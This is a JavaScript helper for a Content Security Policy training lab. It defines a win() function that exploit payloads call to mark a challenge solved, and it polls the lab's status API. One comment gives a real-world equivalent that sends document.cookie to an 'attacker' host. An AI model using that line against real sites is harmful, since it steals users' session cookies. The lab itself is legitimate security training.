/* CSP Lab helper. Loaded by every challenge page (from 'self', /trusted/ or with a nonce). */
(function () {
  'use strict';

  var me = document.currentScript;
  var cid = null;
  try {
    cid = new URL(me ? me.src : '', location.href).searchParams.get('c');
  } catch (e) {}

  function markWin() {
    if (!cid) return;
    try {
      (new Image()).src = location.origin + '/api/win?c=' + encodeURIComponent(cid) + '&t=' + Date.now();
    } catch (e) {}
  }

  /*
   * Lab helper used inside exploit payloads.
   * Beacons the lab server (so the challenge flips to SOLVED), then shows an alert.
   * Real-world equivalent: alert(document.domain) / fetch('//attacker/?'+document.cookie)
   */
  window.win = function (msg) {
    markWin();
    var text = (typeof msg === 'string' && msg) ? msg : 'CSP BYPASSED ✅ — your script executed!';
    setTimeout(function () {
      try { alert(text); } catch (e) {}
    }, 30);
  };

  function paintChallenge(solved) {
    var pill = document.getElementById('solved-pill');
    if (pill) {
      if (solved) {
        pill.textContent = 'SOLVED ✅';
        pill.classList.add('solved');
      }
    }
    var banner = document.getElementById('solved-banner');
    if (banner) banner.hidden = !solved;
  }

  if (cid) {
    function poll() {
      fetch(location.origin + '/api/status', { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (s) { paintChallenge(!!(s && s.solved && s.solved[cid])); })
        .catch(function () {});
    }
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', poll);
    } else {
      poll();
    }
    setInterval(poll, 1200);
  } else {
    function dash() {
      fetch(location.origin + '/api/status', { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (s) {
          var solved = (s && s.solved) || {};
          document.querySelectorAll('[data-badge]').forEach(function (el) {
            var id = el.getAttribute('data-badge');
            if (solved[id]) {
              el.textContent = 'SOLVED ✅';
              el.classList.add('solved');
            } else {
              el.textContent = 'Open →';
              el.classList.remove('solved');
            }
          });
        })
        .catch(function () {});
    }
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', dash);
    } else {
      dash();
    }
    setInterval(dash, 2000);
  }
})();
